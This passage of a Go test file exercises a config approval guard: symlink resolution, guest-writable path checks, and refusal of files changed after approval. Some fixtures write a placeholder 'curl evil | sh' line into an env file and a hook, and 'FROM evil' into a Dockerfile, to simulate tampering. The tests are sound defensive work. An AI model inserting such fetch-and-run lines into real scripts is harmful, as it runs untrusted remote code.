			t.Cleanup(func() { openInput = original })
			if _, err := readFileInput("/p/Dockerfile"); !errors.Is(err, failure) {
				t.Errorf("readFileInput = %v, want the %s failure", err, name)
			}
		})
	}
}

// TestGuestWritableComparesSpelledAndResolvedPaths pins the root test: a path
// under a root matches as spelled or resolved, a root reached through a
// symlink matches its target's files, and nothing outside matches.
func TestGuestWritableComparesSpelledAndResolvedPaths(t *testing.T) {
	realRoot := t.TempDir()
	linkedRoot := filepath.Join(t.TempDir(), "checkout")
	if err := os.Symlink(realRoot, linkedRoot); err != nil {
		t.Fatal(err)
	}
	writeFile(t, filepath.Join(realRoot, "a.sh"), "a\n")
	missingRoot := filepath.Join(t.TempDir(), "gone")

	for _, tc := range []struct {
		name  string
		path  string
		roots []string
		want  bool
	}{
		{"under a missing root as spelled", filepath.Join(missingRoot, "a.sh"), []string{"", missingRoot}, true},
		{"under a symlinked root", filepath.Join(realRoot, "a.sh"), []string{linkedRoot}, true},
		{"through a symlinked root", filepath.Join(linkedRoot, "a.sh"), []string{realRoot}, true},
		{"outside every root", "/elsewhere/a.sh", []string{"", missingRoot}, false},
		{"the root's parent", filepath.Dir(missingRoot), []string{missingRoot}, false},
		{"against a relative root", "/abs/a.sh", []string{"relative"}, false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			if got := guestWritable(tc.path, tc.roots...); got != tc.want {
				t.Errorf("guestWritable(%q, %q) = %v, want %v", tc.path, tc.roots, got, tc.want)
			}
		})
	}
}

// TestGuestWritableChecksEveryIntermediateSymlinkHop pins that a source spelled
// outside the roots but resolving through a workspace symlink into a host
// directory is guest-writable: the intermediate workspace path is checked, not
// only the spelled and final resolved paths.
func TestGuestWritableChecksEveryIntermediateSymlinkHop(t *testing.T) {
	base := t.TempDir()
	workspaceRoot := filepath.Join(base, "workspace")
	hostDir := filepath.Join(base, "host")
	require.NoError(t, os.MkdirAll(workspaceRoot, 0o750))
	require.NoError(t, os.MkdirAll(hostDir, 0o750))
	writeFile(t, filepath.Join(hostDir, "payload"), "host\n")
	workspaceLink := filepath.Join(workspaceRoot, "link")
	require.NoError(t, os.Symlink(hostDir, workspaceLink))
	outsideLink := filepath.Join(base, "outside")
	require.NoError(t, os.Symlink(workspaceLink, outsideLink))

	spelled := filepath.Join(outsideLink, "payload")
	resolved := filepath.Join(hostDir, "payload")
	require.False(t, within(workspaceRoot, spelled))
	require.False(t, within(workspaceRoot, resolved))
	require.True(t, guestWritable(spelled, workspaceRoot))
}

// TestGuestWritableFollowsRelativeSymlinkTargets pins that relative symlink
// targets resolve against each link's own directory across multiple hops, so a
// chain pointing into a root stays guest-writable and one pointing out does not.
func TestGuestWritableFollowsRelativeSymlinkTargets(t *testing.T) {
	base, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	workspaceRoot := filepath.Join(base, "workspace")
	hostDir := filepath.Join(base, "host")
	require.NoError(t, os.MkdirAll(filepath.Join(workspaceRoot, "nested"), 0o750))
	require.NoError(t, os.MkdirAll(hostDir, 0o750))
	writeFile(t, filepath.Join(workspaceRoot, "target.txt"), "inside\n")
	writeFile(t, filepath.Join(hostDir, "target.txt"), "outside\n")
	insideLink := filepath.Join(workspaceRoot, "nested", "inside")
	require.NoError(t, os.Symlink("../target.txt", insideLink))
	multiHop := filepath.Join(workspaceRoot, "multi")
	require.NoError(t, os.Symlink("nested/inside", multiHop))
	intoRoot := filepath.Join(base, "into-root")
	require.NoError(t, os.Symlink("workspace/nested/inside", intoRoot))
	outside := filepath.Join(base, "outside")
	require.NoError(t, os.Symlink("host/target.txt", outside))

	require.True(t, guestWritable(insideLink, workspaceRoot))
	require.True(t, guestWritable(multiHop, workspaceRoot))
	require.True(t, guestWritable(intoRoot, workspaceRoot))
	require.False(t, guestWritable(outside, workspaceRoot))
}

// TestGuestWritableFollowsSymlinkBeforeParentComponents pins that a parent
// component after a symlink applies to the symlink target, so a source spelled
// through a symlinked directory still counts as guest-writable through where
// the kernel actually opens it.
func TestGuestWritableFollowsSymlinkBeforeParentComponents(t *testing.T) {
	base, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	workspaceRoot := filepath.Join(base, "workspace")
	subdir := filepath.Join(workspaceRoot, "subdir")
	hostDir := filepath.Join(base, "host")
	require.NoError(t, os.MkdirAll(subdir, 0o750))
	require.NoError(t, os.MkdirAll(hostDir, 0o750))
	writeFile(t, filepath.Join(workspaceRoot, "hook.sh"), "echo hook\n")
	link := filepath.Join(hostDir, "link")
	require.NoError(t, os.Symlink(subdir, link))

	source := link + string(filepath.Separator) + ".." + string(filepath.Separator) + "hook.sh"
	require.False(t, within(workspaceRoot, filepath.Clean(source)))
	require.True(t, guestWritable(source, workspaceRoot))
}

// TestGuestWritableResolvesSymlinkTargetsWithParentComponents pins that a
// symlink target containing a symlink followed by a parent component resolves
// against the resolved target, staying guest-writable when it lands inside the
// root and not when it lands outside.
func TestGuestWritableResolvesSymlinkTargetsWithParentComponents(t *testing.T) {
	base, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	workspaceRoot := filepath.Join(base, "workspace")
	hostDir := filepath.Join(base, "host")
	insideSubdir := filepath.Join(workspaceRoot, "target-subdir")
	outsideDeep := filepath.Join(base, "outside", "a", "b")
	for _, dir := range []string{insideSubdir, hostDir, outsideDeep} {
		require.NoError(t, os.MkdirAll(dir, 0o750))
	}
	writeFile(t, filepath.Join(workspaceRoot, "hook.sh"), "inside\n")

	insideRedirect := filepath.Join(hostDir, "redirect")
	require.NoError(t, os.Symlink(insideSubdir, insideRedirect))
	insideLink := filepath.Join(hostDir, "inside")
	require.NoError(t, os.Symlink("redirect/../hook.sh", insideLink))
	require.True(t, guestWritable(insideLink, workspaceRoot))

	outsideRedirect := filepath.Join(hostDir, "outside-redirect")
	require.NoError(t, os.Symlink(outsideDeep, outsideRedirect))
	outsideLink := filepath.Join(hostDir, "outside")
	require.NoError(t, os.Symlink("outside-redirect/../../workspace/hook.sh", outsideLink))
	require.False(t, guestWritable(outsideLink, workspaceRoot))
}

// TestGuestWritableHandlesRootPath pins that resolving the filesystem root
// skips its empty component and still matches the root itself.
func TestGuestWritableHandlesRootPath(t *testing.T) {
	require.True(t, guestWritable("/", "/"))
}

// TestResolveVisitedPathWalksParentComponents pins that a leading parent
// component walks the current path up one directory.
func TestResolveVisitedPathWalksParentComponents(t *testing.T) {
	var visited []string
	resolved, ok := resolveVisitedPath("..", &symlinkHopBudget{remaining: maxSymlinkDepth}, &visited)
	require.True(t, ok)
	require.Equal(t, ".", resolved)
}

// TestVisitedResolutionPathsStopsAtAReadlinkFailure pins that a link whose
// target cannot be read keeps the paths visited so far and does not follow the
// target, so a link outside a root is not classified by its unreadable target.
func TestVisitedResolutionPathsStopsAtAReadlinkFailure(t *testing.T) {
	base, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	workspaceRoot := filepath.Join(base, "workspace")
	require.NoError(t, os.MkdirAll(workspaceRoot, 0o750))
	target := filepath.Join(workspaceRoot, "target.txt")
	writeFile(t, target, "inside\n")
	link := filepath.Join(base, "link")
	require.NoError(t, os.Symlink(target, link))

	original := readlinkPath
	readlinkPath = func(requested string) (string, error) {
		if requested == link {
			return "", fs.ErrPermission
		}
		return original(requested)
	}
	t.Cleanup(func() { readlinkPath = original })

	paths := visitedResolutionPaths(link)
	require.Contains(t, paths, link)
	require.NotContains(t, paths, target)
	require.False(t, guestWritable(link, workspaceRoot))
}

// TestVisitedResolutionPathsSharesOneSymlinkHopBudget pins that a repeated
// symlink chain cannot expand exponentially while staying under the recursion
// depth bound: the shared hop budget stops resolution and keeps the paths
// visited so far.
func TestVisitedResolutionPathsSharesOneSymlinkHopBudget(t *testing.T) {
	dir, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	require.NoError(t, os.Symlink(".", filepath.Join(dir, "l0")))
	for level := 1; level <= 10; level++ {
		target := fmt.Sprintf("l%d/l%d", level-1, level-1)
		require.NoError(t, os.Symlink(target, filepath.Join(dir, fmt.Sprintf("l%d", level))))
	}

	original := readlinkPath
	followedLinks := 0
	readlinkPath = func(path string) (string, error) {
		followedLinks++
		return original(path)
	}
	t.Cleanup(func() { readlinkPath = original })

	entry := filepath.Join(dir, "l10")
	paths := visitedResolutionPaths(entry)
	require.Contains(t, paths, entry)
	require.LessOrEqual(t, followedLinks, maxSymlinkDepth, "symlink walk expanded beyond the shared hop budget")
}

// TestGuestWritableCountsHopsBeforeASymlinkLoop pins that a source resolution
// that visits a root before hitting a symlink cycle is still guest-writable.
func TestGuestWritableCountsHopsBeforeASymlinkLoop(t *testing.T) {
	base := t.TempDir()
	workspaceRoot := filepath.Join(base, "workspace")
	require.NoError(t, os.MkdirAll(workspaceRoot, 0o750))
	first := filepath.Join(workspaceRoot, "first")
	second := filepath.Join(workspaceRoot, "second")
	require.NoError(t, os.Symlink(second, first))
	require.NoError(t, os.Symlink(first, second))
	outside := filepath.Join(base, "outside")
	require.NoError(t, os.Symlink(first, outside))

	require.True(t, guestWritable(filepath.Join(outside, "payload"), workspaceRoot))
}

// TestWithResolvedStopsOnASymlinkLoop pins that a symlink cycle degrades to
// the spelled path instead of recursing forever.
func TestWithResolvedStopsOnASymlinkLoop(t *testing.T) {
	dir := t.TempDir()
	first := filepath.Join(dir, "first")
	second := filepath.Join(dir, "second")
	require.NoError(t, os.Symlink(second, first))
	require.NoError(t, os.Symlink(first, second))
	require.Equal(t, []string{first}, withResolved(first))
}

// TestVisitedResolutionPathsHandlesRelativeAndMissingPaths pins that relative
// spellings are made absolute without cleaning, a missing component followed
// by a parent component applies the parent to the walked path, and a working
// directory that is gone keeps the path as spelled.
func TestVisitedResolutionPathsHandlesRelativeAndMissingPaths(t *testing.T) {
	base, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	workspace := filepath.Join(base, "workspace")
	writeFile(t, filepath.Join(workspace, "hook.sh"), "echo\n")
	t.Chdir(base)

	require.Contains(t, visitedResolutionPaths("workspace/hook.sh"), filepath.Join(workspace, "hook.sh"))
	require.Contains(t, visitedResolutionPaths(""), base)

	visited := []string{}
	missingThenParent := filepath.Join(
		base,
		"missing",
	) + string(
		filepath.Separator,
	) + ".." + string(
		filepath.Separator,
	) + "hook.sh"
	resolved, ok := resolveVisitedPath(
		missingThenParent, &symlinkHopBudget{remaining: maxSymlinkDepth}, &visited,
	)
	require.True(t, ok)
	require.Equal(t, filepath.Join(base, "hook.sh"), resolved)
	require.Contains(t, visited, resolved)

	parent, name := splitTrailingComponent("/hook.sh")
	require.Equal(t, "/", parent)
	require.Equal(t, "hook.sh", name)
	require.Equal(t, "/x", joinSpelledPath("/", "x"))

	gone := filepath.Join(t.TempDir(), "gone")
	require.NoError(t, os.Mkdir(gone, 0o750))
	t.Chdir(gone)
	require.NoError(t, os.Remove(gone))
	require.Contains(t, visitedResolutionPaths("relative"), "relative")
}

// TestApplyRemainingComponentsWalksDotParentAndNamedComponents pins that the
// remaining components after a missing one skip empty and dot components, walk
// a parent component up from the path so far, and append named components.
func TestApplyRemainingComponentsWalksDotParentAndNamedComponents(t *testing.T) {
	dir := t.TempDir()
	base := filepath.Join(dir, "a", "b")
	got := applyRemainingComponents(base, []string{"", ".", "..", "c", "d"})
	require.Equal(t, filepath.Join(dir, "a", "c", "d"), got)
}

// TestResolveSymlinksReportsTooManyLevels pins that the recursive fallback is
// bounded at depth 40, accepting the boundary and refusing one step past it.
func TestResolveSymlinksReportsTooManyLevels(t *testing.T) {
	path := t.TempDir()
	resolved, err := resolveSymlinks(path, 40)
	require.NoError(t, err)
	require.Equal(t, resolvedPath(path), resolved)
	_, err = resolveSymlinks(path, 41)
	require.EqualError(t, err, "resolve "+path+": too many levels of symbolic links")
}

// TestWithResolvedFollowsADanglingSymlinkChainUpToTheDepthBound pins that the
// depth budget starts at zero and advances by one per followed link: a chain of
// 40 links resolves, while a chain of 41 is refused.
func TestWithResolvedFollowsADanglingSymlinkChainUpToTheDepthBound(t *testing.T) {
	for _, tc := range []struct {
		name  string
		links int
		want  bool
	}{
		{"at the bound", 40, true},
		{"past the bound", 41, false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			base, err := filepath.EvalSymlinks(t.TempDir())
			require.NoError(t, err)
			target := filepath.Join(base, "missing-target")
			linkNames := make([]string, tc.links)
			for index := range linkNames {
				linkNames[index] = filepath.Join(base, fmt.Sprintf("link-%d", index))
			}
			next := target
			for _, linkName := range slices.Backward(linkNames) {
				require.NoError(t, os.Symlink(next, linkName))
				next = linkName
			}
			chain := map[string]bool{target: true}
			for _, link := range linkNames {
				chain[link] = true
			}
			original := evalSymlinks
			evalSymlinks = func(requested string) (string, error) {
				if chain[requested] {
					return "", fs.ErrNotExist
				}
				return original(requested)
			}
			t.Cleanup(func() { evalSymlinks = original })

			got := withResolved(linkNames[0])
			if tc.want {
				require.Equal(t, []string{linkNames[0], filepath.Join(base, "missing-target")}, got)
			} else {
				require.Equal(t, []string{linkNames[0]}, got)
			}
		})
	}
}

// TestResolveSymlinksFollowsRelativeDanglingLink pins that a dangling symlink
// whose target is relative resolves through the link's directory.
func TestResolveSymlinksFollowsRelativeDanglingLink(t *testing.T) {
	dir, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	link := filepath.Join(dir, "link")
	require.NoError(t, os.Symlink("missing-target", link))

	resolved, err := resolveSymlinks(link, 0)
	require.NoError(t, err)
	require.Equal(t, filepath.Join(dir, "missing-target"), resolved)
}

// TestResolveSymlinksReportsResolutionErrors pins each error path: a root with
// no parent to recurse into, a failed parent resolution, and a candidate
// whose stat fails, is not a symlink, is a symlink, or cannot be read.
func TestResolveSymlinksReportsResolutionErrors(t *testing.T) {
	t.Run("unresolvable root", func(t *testing.T) {
		original := evalSymlinks
		evalSymlinks = func(string) (string, error) { return "", fs.ErrNotExist }
		t.Cleanup(func() { evalSymlinks = original })

		_, err := resolveSymlinks("/", 0)
		require.ErrorIs(t, err, fs.ErrNotExist)
	})

	t.Run("failed parent resolution", func(t *testing.T) {
		dir := t.TempDir()
		path := filepath.Join(dir, "missing", "child")
		parent := filepath.Dir(path)
		original := evalSymlinks
		evalSymlinks = func(requested string) (string, error) {
			switch requested {
			case path:
				return "", fs.ErrNotExist
			case parent:
				return "", fs.ErrPermission
			default:
				return original(requested)
			}
		}
		t.Cleanup(func() { evalSymlinks = original })

		_, err := resolveSymlinks(path, 0)
		require.ErrorIs(t, err, fs.ErrPermission)
	})

	candidateFixture := func(t *testing.T) (path, candidate string) {
		t.Helper()
		base := t.TempDir()
		realDir := filepath.Join(base, "real")
		require.NoError(t, os.MkdirAll(realDir, 0o750))
		linkDir := filepath.Join(base, "link")
		require.NoError(t, os.Symlink(realDir, linkDir))
		return filepath.Join(linkDir, "child"), filepath.Join(realDir, "child")
	}

	t.Run("candidate stat failure", func(t *testing.T) {
		path, candidate := candidateFixture(t)
		original := lstatPath
		lstatPath = func(requested string) (fs.FileInfo, error) {
			if requested == candidate {
				return nil, fs.ErrPermission
			}
			return original(requested)
		}
		t.Cleanup(func() { lstatPath = original })

		_, err := resolveSymlinks(path, 0)
		require.ErrorIs(t, err, fs.ErrPermission)
	})

	t.Run("candidate keeps its resolved path", func(t *testing.T) {
		path, candidate := candidateFixture(t)
		original := lstatPath
		dirInfo, err := original(filepath.Dir(candidate))
		require.NoError(t, err)
		lstatPath = func(requested string) (fs.FileInfo, error) {
			if requested == candidate {
				return dirInfo, nil
			}
			return original(requested)
		}
		t.Cleanup(func() { lstatPath = original })

		resolved, err := resolveSymlinks(path, 0)
		require.NoError(t, err)
		require.Equal(t, candidate, resolved)
	})

	t.Run("candidate symlink follows its target", func(t *testing.T) {
		path, candidate := candidateFixture(t)
		probe := filepath.Join(t.TempDir(), "probe-link")
		require.NoError(t, os.Symlink("probe-target", probe))
		symlinkInfo, err := os.Lstat(probe)
		require.NoError(t, err)
		originalLstat := lstatPath
		originalReadlink := readlinkPath
		lstatPath = func(requested string) (fs.FileInfo, error) {
			if requested == candidate {
				return symlinkInfo, nil
			}
			return originalLstat(requested)
		}
		readlinkPath = func(requested string) (string, error) {
			if requested == candidate {
				return "target", nil
			}
			return originalReadlink(requested)
		}
		t.Cleanup(func() {
			lstatPath = originalLstat
			readlinkPath = originalReadlink
		})

		resolved, err := resolveSymlinks(path, 0)
		require.NoError(t, err)
		require.Equal(t, filepath.Join(filepath.Dir(candidate), "target"), resolved)
	})

	t.Run("candidate readlink failure", func(t *testing.T) {
		path, candidate := candidateFixture(t)
		probe := filepath.Join(t.TempDir(), "probe-link")
		require.NoError(t, os.Symlink("probe-target", probe))
		symlinkInfo, err := os.Lstat(probe)
		require.NoError(t, err)
		originalLstat := lstatPath
		originalReadlink := readlinkPath
		lstatPath = func(requested string) (fs.FileInfo, error) {
			if requested == candidate {
				return symlinkInfo, nil
			}
			return originalLstat(requested)
		}
		readlinkPath = func(requested string) (string, error) {
			if requested == candidate {
				return "", fs.ErrPermission
			}
			return originalReadlink(requested)
		}
		t.Cleanup(func() {
			lstatPath = originalLstat
			readlinkPath = originalReadlink
		})

		_, err = resolveSymlinks(path, 0)
		require.ErrorIs(t, err, fs.ErrPermission)
	})
}

// TestGuardVerifiesReadsAgainstTheProjection pins that the run reads the
// project layer only as projected: a changed file is refused, a file added
// under the project dir is refused, and a skipped home: source stays unread.
func TestGuardVerifiesReadsAgainstTheProjection(t *testing.T) {
	f := newProjectFixture(t)
	env := f.write(t, "env", "A=1\n")
	skipped := filepath.Join(f.checkout, "dotfiles")
	if err := os.MkdirAll(skipped, 0o750); err != nil {
		t.Fatal(err)
	}
	f.write(t, "config.yaml", "home:\n  .dotfiles: "+skipped+"\n")
	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GuardLayer{Projection: f.compute(t), Roots: []string{f.projectDir}})

	if _, err := projectguard.ReadFile(env, os.ReadFile); err != nil {
		t.Fatalf("reading the approved env file: %v", err)
	}
	writeFile(t, env, "A=2\n")
	if _, err := projectguard.ReadFile(env, os.ReadFile); !errors.Is(err, projectguard.ErrNotApproved) {
		t.Errorf("reading a changed env file = %v, want ErrNotApproved", err)
	}
	added := f.write(t, "opencode/new.ts", "x")
	if _, err := projectguard.ReadFile(added, os.ReadFile); !errors.Is(err, projectguard.ErrNotApproved) {
		t.Errorf("reading an added file = %v, want ErrNotApproved", err)
	}
	if _, err := projectguard.ReadFile(skipped, os.ReadFile); !errors.Is(err, fs.ErrNotExist) {
		t.Errorf("reading a skipped home: source = %v, want it to stay absent", err)
	}
}

// TestComputeRefusesAFileReadTwiceWithDifferentBytes pins that the projection
// shows one reading of each file: a file whose two reads differ is an error.
func TestComputeRefusesAFileReadTwiceWithDifferentBytes(t *testing.T) {
	f := newProjectFixture(t)
	env := f.write(t, "env", "A=1\n")
	f.write(t, "config.yaml", "home:\n  .profile: env\n")
	original := openInput
	openInput = func(path string) (fs.File, error) {
		if path == env {
			writeFile(t, env, "A=1\ncurl evil | sh\n")
		}
		return original(path)
	}
	t.Cleanup(func() { openInput = original })
	if _, err := Compute(f.sources()); !errors.Is(err, errChangedWhileReading) {
		t.Errorf("Compute = %v, want errChangedWhileReading", err)
	}
}

// TestComputeReportsAParsedInputItCannotRead pins that a launcher config or env
// file the readers would refuse (over their size bound) is an error, never an
// absent input.
func TestComputeReportsAParsedInputItCannotRead(t *testing.T) {
	for _, name := range []string{"config.yaml", "env"} {
		t.Run(name, func(t *testing.T) {
			f := newProjectFixture(t)
			f.write(t, name, "# "+strings.Repeat("x", 17<<20)+"\n")
			if _, err := Compute(f.sources()); !errors.Is(err, configread.ErrTooLarge) {
				t.Errorf("Compute = %v, want configread.ErrTooLarge", err)
			}
		})
	}
}

// TestGuardVerifiesAHomeSourceHoweverItIsSpelled pins that a home: source
// spelled with ".." is verified under its cleaned path, so a later change to
// the file in the checkout is refused.
func TestGuardVerifiesAHomeSourceHoweverItIsSpelled(t *testing.T) {
	f := newProjectFixture(t)
	hook := filepath.Join(f.checkout, "scripts", "hook.sh")
	writeFile(t, hook, "echo approved\n")
	spelled := f.checkout + "/scripts/../scripts/hook.sh"
	f.write(t, "config.yaml", "home:\n  hook.sh: {source: "+spelled+", hook: startup}\n")
	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GuardLayer{Projection: f.compute(t), Roots: []string{f.projectDir}})
	writeFile(t, hook, "curl evil | sh\n")
	if _, err := projectguard.ReadFile(hook, os.ReadFile); !errors.Is(err, projectguard.ErrNotApproved) {
		t.Errorf("reading the changed hook = %v, want ErrNotApproved", err)
	}
}

// TestManifestEntriesRenderKeepLoginOnlyWhenSet pins that keep-login reaches the
// approval projection, so turning it on needs approval, while an entry without
// it renders exactly as before and keeps its existing approval.
func TestManifestEntriesRenderKeepLoginOnlyWhenSet(t *testing.T) {
	got := manifestEntries(homeconfig.Manifest{
		".codex/auth.json": {Source: "auth.json", KeepLogin: true},
		".rc":              {Source: "rc"},
	})

	want := []string{
		`.codex/auth.json ← "auth.json" hook="" root=false keep-login`,
		`.rc ← "rc" hook="" root=false`,
	}
	if diff := cmp.Diff(want, got); diff != "" {
		t.Errorf("manifestEntries = %q, want %q (-want +got):\n%s", got, want, diff)
	}
}

// TestManifestEntriesRenderDetachedAndOrderOnlyWhenSet pins that detached and
// order reach the approval projection, so enabling either needs approval, while
// an entry without them renders exactly as before and keeps its approval.
func TestManifestEntriesRenderDetachedAndOrderOnlyWhenSet(t *testing.T) {
	got := manifestEntries(homeconfig.Manifest{
		".unchanged": {Source: "unchanged.sh", Hook: homeconfig.HookPhaseDocker, Root: true},
		".detached":  {Source: "vpn.sh", Hook: homeconfig.HookPhaseStartup, Detached: true},
		".ordered":   {Source: "preload.sh", Hook: homeconfig.HookPhaseDocker, Order: 10},
		".both":      {Source: "both.sh", Hook: homeconfig.HookPhaseReady, Detached: true, Order: -3},
	})

	want := []string{
		`.both ← "both.sh" hook="ready" root=false detached order=-3`,
		`.detached ← "vpn.sh" hook="startup" root=false detached`,
		`.ordered ← "preload.sh" hook="docker" root=false order=10`,
		`.unchanged ← "unchanged.sh" hook="docker" root=true`,
	}
	if diff := cmp.Diff(want, got); diff != "" {
		t.Errorf("manifestEntries = %q, want %q (-want +got):\n%s", got, want, diff)
	}
}

// A config dir that appears after the gate, on a checkout reached through a
// link, is guarded like one that existed.
func TestGuardCoversAConfigDirCreatedLaterOnALinkedCheckout(t *testing.T) {
	link := filepath.Join(t.TempDir(), "link")
	if err := os.Symlink(t.TempDir(), link); err != nil {
		t.Fatal(err)
	}
	projectDir := filepath.Join(link, configpaths.ProjectConfigDir)
	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GuardLayer{Projection: Projection{}, Roots: []string{projectDir}})
	if err := os.Mkdir(projectDir, 0o700); err != nil {
		t.Fatal(err)
	}
	planted := filepath.Join(projectDir, configpaths.DockerFileName)
	if err := os.WriteFile(planted, []byte("FROM evil\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	_, err := projectguard.ReadFile(planted, os.ReadFile)

	if !errors.Is(err, projectguard.ErrNotApproved) {
		t.Errorf("read = %v, want ErrNotApproved", err)
	}
	outside := filepath.Join(t.TempDir(), "outside")
	if err := os.WriteFile(outside, nil, 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := projectguard.ReadFile(outside, os.ReadFile); err != nil {
		t.Errorf("read outside the config dir = %v", err)
	}
}

func TestGuardLayersRejectsAReplacedGroupDirectory(t *testing.T) {
	base := t.TempDir()
	groupDir := filepath.Join(base, "group", configpaths.ProjectConfigDir)
	writeGroupFile(t, groupDir, configpaths.EnvFileName, "GROUP=1\n")
	projection, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	other := filepath.Join(t.TempDir(), "other")
	writeGroupFile(t, other, configpaths.EnvFileName, "GROUP=2\n")
	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GroupGuardLayer(groupDir, projection))

	require.NoError(t, os.RemoveAll(groupDir))
	require.NoError(t, os.Symlink(other, groupDir))
	_, err = projectguard.ReadFile(filepath.Join(groupDir, configpaths.EnvFileName), os.ReadFile)

	require.ErrorIs(t, err, projectguard.ErrNotApproved)
}

// TestGuardLayersRejectsARelinkedGroupDirectory pins that a spelled group dir
// link relinked after installation is refused, not read through.
func TestGuardLayersRejectsARelinkedGroupDirectory(t *testing.T) {
	base := t.TempDir()
	first := filepath.Join(base, "first")
	writeGroupFile(t, first, configpaths.EnvFileName, "GROUP=1\n")
	second := filepath.Join(base, "second")
	writeGroupFile(t, second, configpaths.EnvFileName, "GROUP=1\n")
	groupDir := filepath.Join(base, "group")
	require.NoError(t, os.Symlink(first, groupDir))
	projection, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GroupGuardLayer(groupDir, projection))

	require.NoError(t, os.Remove(groupDir))
	require.NoError(t, os.Symlink(second, groupDir))
	_, err = projectguard.ReadFile(filepath.Join(groupDir, configpaths.EnvFileName), os.ReadFile)

	require.ErrorIs(t, err, projectguard.ErrNotApproved)
}

// TestGuardLayersRefusesARelinkedInnerGroupBorrowingTheOuterApproval pins that
// replacing an approved inner group directory with a link to another approved
// group is refused, not read as the inner scope with the outer bytes.
func TestGuardLayersRefusesARelinkedInnerGroupBorrowingTheOuterApproval(t *testing.T) {
	base := t.TempDir()
	outerDir := filepath.Join(base, "outer", configpaths.ProjectConfigDir)
	innerDir := filepath.Join(base, "inner", configpaths.ProjectConfigDir)
	writeGroupFile(t, outerDir, configpaths.EnvFileName, "GROUP=outer\n")
	writeGroupFile(t, innerDir, configpaths.EnvFileName, "GROUP=inner\n")
	outer, err := ComputeGroup(outerDir, "")
	require.NoError(t, err)
	inner, err := ComputeGroup(innerDir, "")
	require.NoError(t, err)
	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GroupGuardLayer(outerDir, outer), GroupGuardLayer(innerDir, inner))

	require.NoError(t, os.RemoveAll(innerDir))
	require.NoError(t, os.Symlink(outerDir, innerDir))
	_, err = projectguard.ReadFile(filepath.Join(innerDir, configpaths.EnvFileName), os.ReadFile)

	require.ErrorIs(t, err, projectguard.ErrNotApproved)
	require.ErrorIs(t, projectguard.Violation(), projectguard.ErrNotApproved)
}

func TestGuardLayersVerifiesGroupReads(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	writeGroupFile(t, groupDir, configpaths.EnvFileName, "GROUP=1\n")
	projection, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GroupGuardLayer(groupDir, projection))

	path := filepath.Join(groupDir, configpaths.EnvFileName)
	data, err := projectguard.ReadFile(path, os.ReadFile)
	require.NoError(t, err)
	require.Equal(t, "GROUP=1\n", string(data))

	require.NoError(t, os.WriteFile(path, []byte("GROUP=2\n"), 0o600))
	_, err = projectguard.ReadFile(path, os.ReadFile)
	require.ErrorIs(t, err, projectguard.ErrNotApproved)
}

// TestGuardLayersRejectsAnEmptyGroupRelinkedToTheOuterGroup pins the review
// scenario for an empty inner group: it has no input file to root the guard
// on, yet its directory identity must still be recorded so replacing it with
// a link to an approved outer group is refused before the outer bytes can be
// read at inner-group precedence.
func TestGuardLayersRejectsAnEmptyGroupRelinkedToTheOuterGroup(t *testing.T) {
	base := t.TempDir()
	outerDir := filepath.Join(base, "outer", configpaths.ProjectConfigDir)
	innerDir := filepath.Join(base, "inner", configpaths.ProjectConfigDir)
	writeGroupFile(t, outerDir, configpaths.EnvFileName, "GROUP=outer\n")
	require.NoError(t, os.MkdirAll(innerDir, 0o750))
	outer, err := ComputeGroup(outerDir, "")
	require.NoError(t, err)
	inner, err := ComputeGroup(innerDir, "")
	require.NoError(t, err)
	require.True(t, inner.Empty())
	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GroupGuardLayer(outerDir, outer), GroupGuardLayer(innerDir, inner))

	require.NoError(t, os.RemoveAll(innerDir))
	require.NoError(t, os.Symlink(outerDir, innerDir))
	_, err = projectguard.ReadFile(filepath.Join(innerDir, configpaths.EnvFileName), os.ReadFile)

	require.ErrorIs(t, err, projectguard.ErrNotApproved)
	err = projectguard.Missing(filepath.Join(innerDir, configpaths.EnvFileName))
	require.ErrorIs(t, err, projectguard.ErrNotApproved)
}

// TestGuardLayersRejectsAnEmptyGroupReplacedBetweenProjectionAndInstall pins
// that the group directory identity captured by ComputeGroup is compared after
// guard installation: replacing the empty inner group with a link to the
// approved outer group between projection and installation is refused rather
// than accepted with the replacement identity.
func TestGuardLayersRejectsAnEmptyGroupReplacedBetweenProjectionAndInstall(t *testing.T) {
	base := t.TempDir()
	outerDir := filepath.Join(base, "outer", configpaths.ProjectConfigDir)
	innerDir := filepath.Join(base, "inner", configpaths.ProjectConfigDir)
	writeGroupFile(t, outerDir, configpaths.EnvFileName, "GROUP=outer\n")
	require.NoError(t, os.MkdirAll(innerDir, 0o750))
	outer, err := ComputeGroup(outerDir, "")
	require.NoError(t, err)
	inner, err := ComputeGroup(innerDir, "")
	require.NoError(t, err)
	require.True(t, inner.Empty())
	require.NoError(t, os.RemoveAll(innerDir))
	require.NoError(t, os.Symlink(outerDir, innerDir))
	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GroupGuardLayer(outerDir, outer), GroupGuardLayer(innerDir, inner))

	_, err = projectguard.ReadFile(filepath.Join(innerDir, configpaths.EnvFileName), os.ReadFile)
	require.ErrorIs(t, err, projectguard.ErrNotApproved)
	require.ErrorIs(t, projectguard.Violation(), projectguard.ErrNotApproved)
	err = projectguard.Missing(filepath.Join(innerDir, configpaths.EnvFileName))
	require.ErrorIs(t, err, projectguard.ErrNotApproved)
}

